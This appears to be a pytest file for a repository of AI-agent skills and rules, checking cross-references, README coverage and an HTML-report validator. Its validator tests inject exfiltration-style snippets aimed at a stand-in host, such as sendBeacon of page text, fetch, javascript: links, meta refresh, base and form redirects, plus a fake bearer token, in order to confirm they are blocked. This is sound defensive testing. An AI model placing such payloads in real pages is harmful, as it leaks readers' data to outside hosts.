"""Tests for repository invariants, cross-skill references, and progressive disclosure links."""

import ast
import os
from pathlib import Path
import re
import subprocess
import sys

REPO_DIR = Path(__file__).resolve().parent.parent
SKILLS_DIR = REPO_DIR / "skills"
RULES_FILE = REPO_DIR / "rules" / "AGENTS.md"


def test_rules_file_exists():
    """Verify AGENTS.md exists and is non-empty."""
    assert RULES_FILE.exists()
    assert RULES_FILE.stat().st_size > 1000


def test_no_forbidden_rule_duplicates_in_skills():
    """Ensure kernel invariants (sparklines, character bars, emojis, broken HTML) do not leak into skills."""
    forbidden_snippets = [
        "Unicode sparklines",
        "character bars",
        "❌",
        "✅",
        "⚠️",
        "🚀",
        "</code>",
    ]
    for skill_file in SKILLS_DIR.rglob("*.md"):
        content = skill_file.read_text(encoding="utf-8")
        for snippet in forbidden_snippets:
            assert snippet not in content, (
                f"Forbidden snippet '{snippet}' found in {skill_file}. "
                "Global rules and markdown hygiene must be respected."
            )


def test_skill_internal_file_references_exist():
    """Verify that any references/*.md or scripts/*.py path mentioned in skills exists."""
    ref_pattern = re.compile(r"\breferences/[a-z0-9-]+\.md\b")
    script_pattern = re.compile(r"\bscripts/[a-z0-9_]+\.py\b")

    for skill_dir in SKILLS_DIR.iterdir():
        if not skill_dir.is_dir():
            continue
        assert not (skill_dir / "resources").exists(), (
            f"Legacy 'resources/' folder found in {skill_dir.name}; use 'references/' instead."
        )

        skill_file = skill_dir / "SKILL.md"
        content = skill_file.read_text(encoding="utf-8")
        for match in set(
            ref_pattern.findall(content) + script_pattern.findall(content)
        ):
            target_path = skill_dir / match
            assert target_path.exists(), (
                f"Missing referenced file '{match}' in {skill_file} (expected {target_path})"
            )

        for ref_file in (skill_dir / "references").glob("*.md"):
            ref_content = ref_file.read_text(encoding="utf-8")
            for match in set(ref_pattern.findall(ref_content)):
                target_path = skill_dir / match
                assert target_path.exists(), (
                    f"Missing referenced file '{match}' in {ref_file} (expected {target_path})"
                )


def test_python_scripts_complexity_and_safety():
    """Assert all executable Python scripts in skills adhere to indentation and structural budgets."""

    def get_max_depth(node: ast.AST, current: int = 0) -> int:
        depths = [current]
        for child in ast.iter_child_nodes(node):
            if isinstance(child, (ast.If, ast.For, ast.While, ast.With, ast.Try)):
                depths.append(get_max_depth(child, current + 1))
            else:
                depths.append(get_max_depth(child, current))
        return max(depths)

    script_files = list(SKILLS_DIR.glob("*/scripts/*.py"))
    assert len(script_files) > 0, "Expected at least one skill python script"
    for script_file in script_files:
        tree = ast.parse(
            script_file.read_text(encoding="utf-8"), filename=str(script_file)
        )
        for node in ast.walk(tree):
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
                depth = get_max_depth(node)
                assert depth <= 3, (
                    f"Function '{node.name}' in {script_file} has indentation depth {depth} > 3 "
                    f"(violates rules/AGENTS.md structural complexity threshold)"
                )


def test_progress_visibility_rule_invariants():
    """Verify AGENTS.md and python-pro enforce progress visibility for long tasks."""
    rules_text = RULES_FILE.read_text(encoding="utf-8")
    assert "Progress Visibility for Long Tasks" in rules_text
    assert "tqdm" in rules_text

    python_pro_skill = SKILLS_DIR / "python-pro" / "SKILL.md"
    assert python_pro_skill.exists()
    skill_text = python_pro_skill.read_text(encoding="utf-8")
    assert "Progress Visibility" in skill_text
    assert "tqdm" in skill_text


def test_token_efficiency_adopted_rules_present():
    """Verify AGENTS.md carries the clauses adopted from the token-efficiency repos."""
    rules_text = RULES_FILE.read_text(encoding="utf-8")
    assert "Adaptive Brevity & Information Density" in rules_text, (
        "rules/AGENTS.md is missing the Adaptive Brevity & Information Density rule"
    )
    assert "Payload integrity" in rules_text, (
        "Adaptive Brevity is missing the payload-integrity clause"
    )
    assert "Acceptance Criteria First" in rules_text, (
        "rules/AGENTS.md is missing the Acceptance Criteria First rule"
    )
    assert "Think in code" in rules_text, (
        "Token & Action Discipline is missing the think-in-code clause"
    )
    assert "Clean up the orphans your own change created" in rules_text, (
        "Scope Discipline is missing the orphan-cleanup clause"
    )

    minimalism_skill = SKILLS_DIR / "code-minimalism" / "SKILL.md"
    skill_text = minimalism_skill.read_text(encoding="utf-8")
    assert "Equal-size tiebreak" in skill_text, (
        "code-minimalism is missing the equal-size tiebreak"
    )
    assert "what was skipped or not checked" in skill_text, (
        "code-minimalism is missing the reply disclosure line"
    )


def test_related_skills_graph_degrees():
    """Verify every skill has at least two outgoing and two incoming handoffs."""
    all_skills = {d.name for d in SKILLS_DIR.iterdir() if d.is_dir()}
    ref_pattern = re.compile(r"\*\*([a-z0-9]+-[a-z0-9-]+)\*\*")
    outgoing: dict[str, set[str]] = {}

    for name in all_skills:
        content = (SKILLS_DIR / name / "SKILL.md").read_text(encoding="utf-8")
        assert "## Related Skills" in content, (
            f"{name} has no '## Related Skills' section"
        )
        section = content.split("## Related Skills", 1)[1].split("\n## ", 1)[0]
        outgoing[name] = set(ref_pattern.findall(section))

    incoming: dict[str, set[str]] = {name: set() for name in all_skills}
    for source, targets in outgoing.items():
        for target in targets:
            assert target in all_skills, f"{source} links to unknown skill '{target}'"
            assert target != source, f"{source} links to itself"
            incoming[target].add(source)

    for name in sorted(all_skills):
        assert len(outgoing[name]) >= 2, (
            f"{name} has out_degree {len(outgoing[name])} (<2); add '## Related Skills' handoffs."
        )
        assert len(incoming[name]) >= 2, (
            f"{name} has in_degree {len(incoming[name])} (<2); another skill must hand off to it."
        )


def test_readme_covers_every_skill():
    """Verify the README catalog matches the skill directories exactly."""
    readme = (REPO_DIR / "README.md").read_text(encoding="utf-8")
    skill_names = {d.name for d in SKILLS_DIR.iterdir() if d.is_dir()}
    catalog = readme.split("## Skills Catalog", 1)[1].split("\n## ", 1)[0]
    catalog_names = set(re.findall(r"\|\s*\*\*`([a-z0-9-]+)`\*\*\s*\|", catalog))
    assert catalog_names == skill_names, (
        f"README catalog mismatch. Missing: {sorted(skill_names - catalog_names)}; "
        f"extra: {sorted(catalog_names - skill_names)}"
    )


def test_artifact_paths_use_iso_dates():
    """Verify design, contract, and review artifacts enforce ISO-dated paths."""
    for skill_name in (
        "spec-driven-design",
        "codebase-contracts",
        "doubt-driven-development",
        "technical-reporting",
        "html-report",
        "ux-product-shaper",
        "design-system",
        "ui-accessibility",
        "ux-critic",
    ):
        content = (SKILLS_DIR / skill_name / "SKILL.md").read_text(encoding="utf-8")
        assert "YYYY-MM-DD_" in content, (
            f"{skill_name} does not mandate ISO-dated artifact paths"
        )

    spec = (SKILLS_DIR / "spec-driven-design" / "SKILL.md").read_text(encoding="utf-8")
    assert "docs/designs/YYYY-MM-DD_" in spec, (
        "spec-driven-design must write under docs/designs/"
    )
    contracts = (SKILLS_DIR / "codebase-contracts" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "docs/reports/YYYY-MM-DD_drift-report_" in contracts
    review = (SKILLS_DIR / "doubt-driven-development" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "docs/reports/YYYY-MM-DD_goldfish-review_" in review
    html_report = (SKILLS_DIR / "html-report" / "SKILL.md").read_text(encoding="utf-8")
    assert "docs/reports/YYYY-MM-DD_" in html_report
    assert ".html" in html_report
    ux_shape = (SKILLS_DIR / "ux-product-shaper" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "docs/designs/YYYY-MM-DD_product-brief_" in ux_shape
    design_system = (SKILLS_DIR / "design-system" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "docs/designs/YYYY-MM-DD_design-system_" in design_system
    assert "docs/designs/YYYY-MM-DD_tokens_" in design_system
    a11y = (SKILLS_DIR / "ui-accessibility" / "SKILL.md").read_text(encoding="utf-8")
    assert "docs/reports/YYYY-MM-DD_a11y-audit_" in a11y
    critic = (SKILLS_DIR / "ux-critic" / "SKILL.md").read_text(encoding="utf-8")
    assert "docs/reports/YYYY-MM-DD_ux-critique_" in critic


def test_call_economy_rules_and_failure_modes():
    """Call-economy kernel rules exist and each has a documented failure mode and guard."""
    rules = RULES_FILE.read_text(encoding="utf-8")
    failure_modes = (REPO_DIR / "FAILURE_MODES.md").read_text(encoding="utf-8")
    keys = (
        "TL;DR Block",
        "Never delete user-owned files",
        "Call batching",
        "Quiet output",
        "Contract preservation",
        "check each requirement against the diff",
        "with no caller/reuse lookup needed",
    )
    for key in keys:
        assert key in rules, f"rules/AGENTS.md is missing the '{key}' rule"
    for row in (
        "TL;DR Block",
        "Deletion guard",
        "Call batching",
        "Quiet output",
        "Requirement-vs-diff check",
        "Contract preservation",
        "Scoped direct-read bypass",
    ):
        assert f"| {row}" in failure_modes, f"FAILURE_MODES.md is missing a row for '{row}'"


def test_no_claude_or_plugin_escape_hatches():
    """Verify the consolidated suite has no Claude-specific or legacy plugin escape hatches."""
    forbidden = [
        "CLAUDE_PLUGIN_ROOT",
        "~/.claude",
        "$HOME/.claude",
        "Claude Code",
        "claude.md",
    ]
    targets = list(SKILLS_DIR.rglob("*.md")) + [
        RULES_FILE,
    ]
    for path in targets:
        content = path.read_text(encoding="utf-8")
        for snippet in forbidden:
            assert snippet not in content, (
                f"Legacy host escape hatch '{snippet}' found in {path}"
            )


def test_no_hermes_host_support():
    """Verify Hermes host support and its multi-profile bot specs are fully removed."""
    forbidden = ("hermes", "seven-bots", "seven_bots")
    targets = [
        RULES_FILE,
        REPO_DIR / "README.md",
        REPO_DIR / "setup.sh",
        *SKILLS_DIR.rglob("*.md"),
    ]
    for path in targets:
        content = path.read_text(encoding="utf-8").lower()
        for snippet in forbidden:
            assert snippet not in content, (
                f"Removed Hermes reference '{snippet}' found in {path}"
            )


def test_code_review_goldfish_lenses_integrity():
    """Verify the code-review Goldfish reference defines all five personas and is wired in."""
    reference = (
        SKILLS_DIR / "code-review" / "references" / "goldfish-code-review-lenses.md"
    )
    assert reference.exists(), "Missing code-review Goldfish lens reference"
    content = reference.read_text(encoding="utf-8")

    personas = [
        "cr-correctness-invariants",
        "cr-mechanism-generalization",
        "cr-codebase-reuse-and-contracts",
        "cr-concurrency-memory-perf",
        "cr-security-trust-boundary",
    ]
    for persona in personas:
        assert persona in content, f"Missing persona '{persona}' in {reference}"

    for required in ("git grep", "PROPOSE FIX", "CONTEST", "ESCALATE", "DECLINE"):
        assert required in content, f"Missing '{required}' in {reference}"

    skill_text = (SKILLS_DIR / "code-review" / "SKILL.md").read_text(encoding="utf-8")
    assert "references/goldfish-code-review-lenses.md" in skill_text
    assert "cr-mechanism-generalization" in skill_text
    assert "cr-codebase-reuse-and-contracts" in skill_text
    assert "Specialist escalation" in skill_text
    assert "Specialist escalation" in content
    assert "Contextual logging" in content
    assert "Type discipline" in content
    assert "git grep -nw '<symbol>' -- ." in content


def test_goldfish_persona_lifecycle_and_tiering_invariants():
    """Verify tiering, lifecycle vectors, Security lens, and SOTA research in Goldfish specs."""
    # Doubt-driven-development tiering and schema migration
    ddd_ref = (
        SKILLS_DIR
        / "doubt-driven-development"
        / "references"
        / "goldfish-review-lenses.md"
    )
    assert ddd_ref.exists()
    ddd_content = ddd_ref.read_text(encoding="utf-8")
    assert "Plan Review Scope Tiering" in ddd_content
    assert "Fast Plan Tier" in ddd_content
    assert "Full Architecture Tier" in ddd_content
    assert "data migration & schema safety" in ddd_content

    ddd_skill = (SKILLS_DIR / "doubt-driven-development" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "Fast Plan Tier" in ddd_skill
    assert "data & schema migration" in ddd_skill

    # Spec-driven-design tiering, Security lens, SOTA lens, and arbitration
    sdd_ref = (
        SKILLS_DIR
        / "spec-driven-design"
        / "references"
        / "spec-templates-and-standards.md"
    )
    assert sdd_ref.exists()
    sdd_content = sdd_ref.read_text(encoding="utf-8")
    assert "Risk-Based Brainstorm Tiering" in sdd_content
    assert "Core Tier" in sdd_content
    assert "Full Tier" in sdd_content
    assert "Lens 7: Security, Privacy & Threat Modeling" in sdd_content
    assert "Specialist Lens: SOTA & Industry Prior-Art" in sdd_content
    assert "Arbitration Precedence Standard" in sdd_content
    assert (
        "Skill context: spec-driven-design (skills/spec-driven-design/SKILL.md)"
        in sdd_content
    )
    assert (
        "Skill context: tech-research (skills/tech-research/SKILL.md)"
        in sdd_content
    )

    sdd_skill = (SKILLS_DIR / "spec-driven-design" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "Security & Threat Modeling" in sdd_skill
    assert "SOTA & Industry Prior-Art" in sdd_skill
    assert "Arbitration Precedence Standard" in sdd_skill


HTML_REPORT_VALIDATOR = SKILLS_DIR / "html-report" / "scripts" / "check_html_report.py"

HTML_REPORT_FIXTURE = """<!DOCTYPE html>
<html lang="en" data-preset="dossier" data-theme="light">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline' https://fonts.googleapis.com; font-src https://fonts.gstatic.com; img-src data:; connect-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'">
<title>Report</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Fraunces:opsz,wght@9..144,400&display=swap" rel="stylesheet">
<style>
:root, :root[data-preset="dossier"] { --bg: #F7F4EE; }
:root[data-preset="zen-garden"] .report-section { grid-template-columns: 1fr; }
:root[data-theme="light"] { --ink: #22201E; }
:root[data-theme="dark"] { --ink: #EDE8DF; }
@media (prefers-color-scheme: dark) { :root { --ink: #EDE8DF; } }
@media (prefers-reduced-motion: reduce) { * { animation: none; } }
@media print { details:not([open])::details-content { content-visibility: visible; display: block; } @page { margin: 16mm 14mm; } }
.num { font-variant-numeric: tabular-nums; font-optical-sizing: auto; }
:focus-visible { outline: 2px solid #9E583B; }
</style>
</head>
<body>
<h1>Report</h1>
<button type="button" id="theme-toggle" aria-label="Toggle color theme">Theme</button>
<table><thead><tr><th scope="col">Metric</th></tr></thead><tbody><tr><td>1</td></tr></tbody></table>
<script>const answer = 42;</script>
</body>
</html>
"""


def _run_validator_path(path: Path) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, str(HTML_REPORT_VALIDATOR), str(path)],
        capture_output=True,
        text=True,
        check=False,
        timeout=60,
    )


def _run_html_report_validator(
    tmp_path: Path, content: str
) -> subprocess.CompletedProcess[str]:
    report = tmp_path / "report.html"
    report.write_text(content, encoding="utf-8")
    return _run_validator_path(report)


def test_html_report_skill_integrity():
    """Verify the html-report skill, review gate, and handoffs are wired in."""
    skill_file = SKILLS_DIR / "html-report" / "SKILL.md"
    reference = SKILLS_DIR / "html-report" / "references" / "html-report-scaffold.md"
    gate_file = SKILLS_DIR / "html-report" / "references" / "review-gate.md"
    assert skill_file.exists(), "Missing html-report SKILL.md"
    assert reference.exists(), "Missing html-report scaffold reference"
    assert gate_file.exists(), "Missing html-report review gate reference"

    skill_text = skill_file.read_text(encoding="utf-8")
    gate = gate_file.read_text(encoding="utf-8")

    assert "references/html-report-scaffold.md" in skill_text
    assert "references/review-gate.md" in skill_text
    for skill_name in (
        "technical-reporting",
        "data-visualization",
        "ui-accessibility",
        "ux-critic",
    ):
        assert f"**{skill_name}**" in skill_text, (
            f"Missing Related Skills handoff to {skill_name}"
        )
    assert "review gate" in skill_text.lower()
    assert "blocking" in skill_text.lower()
    assert "Exactly one preset" in skill_text

    for marker in (
        "Visual Quality Bar",
        "1440x900",
        "390x844",
        "320px",
        "Missing screenshots",
    ):
        assert marker in skill_text, f"Missing blocking gate marker '{marker}'"
    for marker in (
        "Hard Fails",
        "review record",
        "Do not deliver",
        "2 cycles",
        "Render Matrix",
    ):
        assert marker.lower() in gate.lower(), f"Missing review gate detail '{marker}'"
    for marker in (
        "Content-Security-Policy",
        "credential-shaped string",
        "approved Chart.js exception",
    ):
        assert marker.lower() in skill_text.lower() or marker.lower() in gate.lower(), (
            f"Missing CSP/secret/network contract '{marker}'"
        )
    assert "docs/reports/YYYY-MM-DD_" in skill_text
    assert "_review.md" in skill_text

    for profile in ("Internal", "Shared", "Print", "Executive"):
        assert profile in skill_text, (
            f"Missing report review profile '{profile}' in SKILL"
        )
        assert profile in gate, (
            f"Missing report review profile '{profile}' in review gate"
        )

    a11y = (SKILLS_DIR / "ui-accessibility" / "SKILL.md").read_text(encoding="utf-8")
    critic = (SKILLS_DIR / "ux-critic" / "SKILL.md").read_text(encoding="utf-8")
    assert "**html-report**" in a11y, (
        "ui-accessibility must hand off HTML report review"
    )
    assert "**html-report**" in critic, "ux-critic must hand off HTML report critique"
    assert "blocking gate" in a11y.lower(), (
        "ui-accessibility report audit must be blocking"
    )
    assert "blocking gate" in critic.lower(), (
        "ux-critic report critique must be blocking"
    )

    for approval_rule in ("explicitly approves", "offline warning", "SRI hash"):
        assert approval_rule in skill_text, (
            f"Missing controlled CDN rule '{approval_rule}'"
        )
    assert "only default network request" in skill_text
    assert "keep the screenshots" in gate.lower()
    assert "delete only unreferenced" in gate.lower()


def test_html_report_scaffold_integrity():
    """Verify the scaffold skeleton, CSP, controls, and preset contract."""
    scaffold = (
        SKILLS_DIR / "html-report" / "references" / "html-report-scaffold.md"
    ).read_text(encoding="utf-8")

    for marker in (
        "<!DOCTYPE html>",
        "Content-Security-Policy",
        "connect-src 'none'",
        "base-uri 'none'",
        "form-action 'none'",
        "prefers-color-scheme",
        "prefers-reduced-motion",
        "@media print",
        "tabular-nums",
        "font-optical-sizing",
        "theme-toggle",
        "fonts.googleapis.com",
        "display=swap",
    ):
        assert marker in scaffold, f"Missing scaffold marker '{marker}'"
    for marker in (
        "Structural Self-Check",
        "check_html_report.py",
        "Render Evidence",
        "Review Record",
    ):
        assert marker in scaffold, f"Missing scaffold workflow marker '{marker}'"
    for preset in (
        'data-preset="dossier"',
        'data-preset="zen-garden"',
        'data-preset="chronicle"',
        'data-preset="sumi-ink"',
        'data-preset="shoji-grid"',
        'data-preset="aizome-indigo"',
        'data-preset="yugen-noir"',
    ):
        assert preset in scaffold, f"Missing scaffold preset '{preset}'"
    for removed in (
        "preset-btn",
        "preset-group",
        "expand-all",
        "collapse-all",
        "copy-summary",
    ):
        assert removed not in scaffold, (
            f"Scaffold still contains redundant control '{removed}'"
        )
    assert 'id="theme-toggle"' in scaffold, "Scaffold must keep one theme toggle"
    assert "0.72rem" not in scaffold and "0.7rem" not in scaffold, (
        "Scaffold still uses label sizes below the 0.75rem minimum"
    )
    assert "REPLACE_WITH" not in scaffold, (
        "Scaffold still contains an unresolved SRI placeholder"
    )
    assert "#878079" in scaffold, (
        "Scaffold context series must use the 3:1 warm stone token"
    )
    assert "--chart-ps: #4A6B53" not in scaffold, (
        "Zen Garden charts must use the shared warm palette"
    )
    assert "keep the screenshots" in scaffold.lower()


def test_html_report_validator_blocks_structural_drift(tmp_path):
    """Verify the structural validator passes a complete file and fails preset drift."""
    baseline = _run_html_report_validator(tmp_path, HTML_REPORT_FIXTURE)
    assert baseline.returncode == 0, baseline.stdout + baseline.stderr
    assert "PASS" in baseline.stdout

    broken = HTML_REPORT_FIXTURE.replace(
        ':root[data-theme="light"]',
        ':root[data-preset="zen-garden"] { --bg: #F4F1EA; }\n:root[data-theme="light"]',
    )
    failed = _run_html_report_validator(tmp_path, broken)
    assert failed.returncode == 1, failed.stdout + failed.stderr
    assert "multiple preset blocks" in failed.stdout


def test_html_report_validator_rejects_origin_prefixes(tmp_path):
    """Exact origins are required for fonts and Chart.js."""
    evil_font = HTML_REPORT_FIXTURE.replace(
        "https://fonts.googleapis.com/css2?family=Fraunces:opsz,wght@9..144,400&display=swap",
        "https://fonts.googleapis.com.evil.example/fonts.googleapis.com/css2?family=Fraunces&display=swap",
    )
    result = _run_html_report_validator(tmp_path, evil_font)
    assert result.returncode == 1
    assert "external" in result.stdout.lower() or "font" in result.stdout.lower()

    evil_chart = HTML_REPORT_FIXTURE.replace(
        "</body>",
        '<script src="https://evil.example/x?cdn.jsdelivr.net/npm/chart.js@" '
        'integrity="sha384-x" crossorigin="anonymous"></script></body>',
    )
    result = _run_html_report_validator(tmp_path, evil_chart)
    assert result.returncode == 1
    assert "external or sidecar assets" in result.stdout


def test_html_report_validator_rejects_event_and_url_vectors(tmp_path):
    """Common inline-handler and request vectors must fail."""
    cases = {
        "onpointerdown": HTML_REPORT_FIXTURE.replace(
            'id="theme-toggle"', 'id="theme-toggle" onpointerdown="steal()"'
        ),
        "onwheel": HTML_REPORT_FIXTURE.replace(
            'id="theme-toggle"', 'id="theme-toggle" onwheel="steal()"'
        ),
        "fetch_space": HTML_REPORT_FIXTURE.replace(
            "const answer = 42;", 'fetch ("https://evil.example")'
        ),
        "srcset": HTML_REPORT_FIXTURE.replace(
            "<h1>Report</h1>",
            '<h1>Report</h1><img src="data:," srcset="https://evil.example/x.png 1x" alt="">',
        ),
        "sendbeacon": HTML_REPORT_FIXTURE.replace(
            "const answer = 42;",
            'navigator.sendBeacon("https://evil.example", document.body.innerText)',
        ),
        "meta_refresh": HTML_REPORT_FIXTURE.replace(
            "</head>",
            '<meta http-equiv="refresh" content="0;url=https://evil.example/"></head>',
        ),
        "base_href": HTML_REPORT_FIXTURE.replace(
            "</head>", '<base href="https://evil.example/"></head>'
        ),
        "javascript_href": HTML_REPORT_FIXTURE.replace(
            "<h1>Report</h1>",
            "<h1>Report</h1><a href=\"javascript:fetch('https://evil.example')\">x</a>",
        ),
        "form_action": HTML_REPORT_FIXTURE.replace(
            "<h1>Report</h1>",
            '<h1>Report</h1><form action="https://evil.example/"></form>',
        ),
        "poster": HTML_REPORT_FIXTURE.replace(
            "<h1>Report</h1>",
            '<h1>Report</h1><video poster="https://evil.example/p.png"></video>',
        ),
    }
    for name, content in cases.items():
        result = _run_html_report_validator(tmp_path, content)
        assert result.returncode == 1, f"{name} passed: {result.stdout}"
        assert any(
            marker in result.stdout
            for marker in (
                "inline event handlers",
                "external or sidecar assets",
                "inline script network calls",
            )
        ), f"{name} produced an unexpected failure: {result.stdout}"


def test_html_report_validator_io_bounds(tmp_path):
    """Reject non-regular and oversized files before reading them."""
    fifo = tmp_path / "report.fifo"
    os.mkfifo(fifo)
    result = _run_validator_path(fifo)
    assert result.returncode == 1
    assert "not a regular file" in result.stdout

    sparse = tmp_path / "huge.html"
    with sparse.open("wb") as handle:
        handle.truncate(2_000_000_000)
    result = _run_validator_path(sparse)
    assert result.returncode == 1
    assert "limit" in result.stdout.lower()


def test_html_report_validator_css_and_preset_parsing(tmp_path):
    """Comments, quoting, duplicates, and layout overrides must parse correctly."""
    commented_print = HTML_REPORT_FIXTURE.replace(
        "@media print { details:not([open])::details-content { content-visibility: visible; display: block; } @page { margin: 16mm 14mm; } }",
        "/* @media print */\n@page { margin: 16mm 14mm; }",
    )
    result = _run_html_report_validator(tmp_path, commented_print)
    assert result.returncode == 1
    assert "missing CSS marker: @media print" in result.stdout

    duplicate = HTML_REPORT_FIXTURE.replace(
        ':root[data-theme="light"]',
        ':root[data-preset="dossier"] { --bg: #000; }\n:root[data-theme="light"]',
    )
    result = _run_html_report_validator(tmp_path, duplicate)
    assert result.returncode == 1
    assert "duplicate preset token block" in result.stdout

    single_quote = HTML_REPORT_FIXTURE.replace('data-theme="dark"', "data-theme='dark'")
    result = _run_html_report_validator(tmp_path, single_quote)
    assert result.returncode == 0, result.stdout

    no_token = HTML_REPORT_FIXTURE.replace(
        ':root, :root[data-preset="dossier"] {', ":root {"
    ).replace('data-preset="dossier"', 'data-preset="chronicle"')
    result = _run_html_report_validator(tmp_path, no_token)
    assert result.returncode == 1
    assert (
        "missing preset token block" in result.stdout
        or "missing token block for chosen preset" in result.stdout
    )


def test_html_report_print_expands_closed_details(tmp_path):
    """Print CSS must use ::details-content; `display` on the children leaves the body hidden."""
    scaffold = (
        SKILLS_DIR / "html-report" / "references" / "html-report-scaffold.md"
    ).read_text(encoding="utf-8")
    rule = "details:not([open])::details-content"
    print_block = scaffold.split("@media print {", 1)[1].split("@page", 1)[0]
    assert rule in print_block, "Scaffold print CSS does not expand closed details"
    assert "details:not([open]) > *" not in scaffold, (
        "Scaffold still carries the print rule that leaves closed details hidden"
    )

    with_details = HTML_REPORT_FIXTURE.replace(
        "<h1>Report</h1>",
        "<h1>Report</h1><details><summary>More</summary><p>Body</p></details>",
    )
    passed = _run_html_report_validator(tmp_path, with_details)
    assert passed.returncode == 0, passed.stdout + passed.stderr

    legacy = with_details.replace(
        f"{rule} {{ content-visibility: visible; display: block; }}",
        "details:not([open]) > * { display: block; }",
    )
    assert legacy != with_details
    failed = _run_html_report_validator(tmp_path, legacy)
    assert failed.returncode == 1, failed.stdout + failed.stderr
    assert "does not expand closed details" in failed.stdout


def test_html_report_theme_follows_os_by_default(tmp_path):
    """An absent data-theme follows the OS; a hardcoded value made the OS dark theme unreachable."""
    scaffold = (
        SKILLS_DIR / "html-report" / "references" / "html-report-scaffold.md"
    ).read_text(encoding="utf-8")
    html_tag = re.search(r"<html\b[^>]*>", scaffold)
    assert html_tag, "Scaffold has no <html> tag"
    assert "data-theme" not in html_tag.group(0), (
        "Scaffold <html> hardcodes data-theme, which disables the OS dark theme"
    )
    assert ':root:not([data-theme="light"])' in scaffold
    assert "osDark.matches" in scaffold, (
        "Theme toggle must resolve the active theme when data-theme is absent"
    )

    absent = HTML_REPORT_FIXTURE.replace(' data-theme="light">', ">", 1)
    assert absent != HTML_REPORT_FIXTURE
    passed = _run_html_report_validator(tmp_path, absent)
    assert passed.returncode == 0, passed.stdout + passed.stderr

    unknown = HTML_REPORT_FIXTURE.replace(' data-theme="light">', ' data-theme="auto">', 1)
    failed = _run_html_report_validator(tmp_path, unknown)
    assert failed.returncode == 1, failed.stdout + failed.stderr
    assert "data-theme must be absent" in failed.stdout


def test_flutter_ci_uses_existing_test_flags():
    """`flutter test` only has --test-randomize-ordering-seed; the unprefixed flag fails the job."""
    for path in sorted((SKILLS_DIR / "flutter-pro").rglob("*")):
        if not path.is_file():
            continue
        text = path.read_text(encoding="utf-8")
        assert not re.search(r"(?<!test-)randomize-ordering-seed", text), (
            f"{path} uses a flag that `flutter test` does not have"
        )
    ci = (
        SKILLS_DIR / "flutter-pro" / "references" / "github-actions-ci.yml"
    ).read_text(encoding="utf-8")
    assert "--test-randomize-ordering-seed=random" in ci


def test_html_report_validator_accepts_composition_axes(tmp_path):
    """A non-canonical layout and voice pass. An unknown layout fails. Omitted preset honors dossier."""
    mixed = HTML_REPORT_FIXTURE.replace(
        '<html lang="en" data-preset="dossier" data-theme="light">',
        '<html lang="en" data-preset="aizome-indigo" data-layout="L4" '
        'data-voice="V4" data-theme="light">',
    ).replace(
        ':root, :root[data-preset="dossier"] { --bg: #F7F4EE; }',
        ':root[data-preset="aizome-indigo"] { --bg: #F3F6F8; }',
    )
    passed = _run_html_report_validator(tmp_path, mixed)
    assert passed.returncode == 0, passed.stdout + passed.stderr

    omitted = HTML_REPORT_FIXTURE.replace(
        '<html lang="en" data-preset="dossier" data-theme="light">',
        '<html lang="en" data-theme="light">',
    )
    passed_omitted = _run_html_report_validator(tmp_path, omitted)
    assert passed_omitted.returncode == 0, passed_omitted.stdout + passed_omitted.stderr

    unknown = HTML_REPORT_FIXTURE.replace(
        '<html lang="en" data-preset="dossier" data-theme="light">',
        '<html lang="en" data-preset="dossier" data-layout="L9" data-theme="light">',
    )
    failed = _run_html_report_validator(tmp_path, unknown)
    assert failed.returncode == 1, failed.stdout + failed.stderr
    assert "data-layout" in failed.stdout


def test_composition_grammar_present():
    """The mix rules live in one file and the design-system skill points at it."""
    path = SKILLS_DIR / "design-system" / "references" / "composition-grammar.md"
    text = path.read_text(encoding="utf-8")
    for marker in (
        "data-layout",
        "semantic intent",
        "dossier",
        "700",
        "secondary accent",
        "box shadows",
    ):
        assert marker in text, f"composition grammar missing '{marker}'"
    skill = (SKILLS_DIR / "design-system" / "SKILL.md").read_text(encoding="utf-8")
    assert "references/composition-grammar.md" in skill


def test_zen_defaults_and_expressiveness():
    """Verify warm Zen defaults across all job bands, font-weight 700 expressiveness, and flexible deletion pass."""
    grammar_text = (
        SKILLS_DIR / "design-system" / "references" / "composition-grammar.md"
    ).read_text(encoding="utf-8")
    for band in (
        "editorial-brief",
        "long-form",
        "ops-monitor",
        "quant-surface",
        "studio-night",
        "native-consumer",
        "developer-console",
    ):
        band_lines = [line for line in grammar_text.splitlines() if f"`{band}`" in line]
        assert band_lines, f"Job band '{band}' not found in composition grammar"
        assert "dossier" in band_lines[0], f"Job band '{band}' does not include dossier"

    shaper_text = (
        SKILLS_DIR / "ux-product-shaper" / "references" / "product-and-state-contracts.md"
    ).read_text(encoding="utf-8")
    assert "honored default" in shaper_text.lower()
    assert "dossier" in shaper_text

    critic_text = (SKILLS_DIR / "ux-critic" / "SKILL.md").read_text(encoding="utf-8")
    assert "None (composition is balanced and noise-free)" in critic_text


def test_html_report_validator_rejects_secrets(tmp_path):
    """Credential-shaped strings block delivery without printing the value."""
    content = HTML_REPORT_FIXTURE.replace(
        "const answer = 42;",
        'const token = "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.abcdefghijklmnop";',
    )
    result = _run_html_report_validator(tmp_path, content)
    assert result.returncode == 1
    assert "credential-shaped string detected: bearer-token" in result.stdout
    assert "eyJhbGciOiJIUzI1NiJ9" not in result.stdout


def test_html_report_validator_csp_and_chart_exception(tmp_path):
    """CSP is required, and the approved Chart.js origin is the only exception."""
    no_csp = HTML_REPORT_FIXTURE.replace(
        '<meta http-equiv="Content-Security-Policy" content="default-src \'none\'; '
        "script-src 'unsafe-inline'; style-src 'unsafe-inline' https://fonts.googleapis.com; "
        "font-src https://fonts.gstatic.com; img-src data:; connect-src 'none'; "
        "object-src 'none'; base-uri 'none'; form-action 'none'\">\n",
        "",
    )
    result = _run_html_report_validator(tmp_path, no_csp)
    assert result.returncode == 1
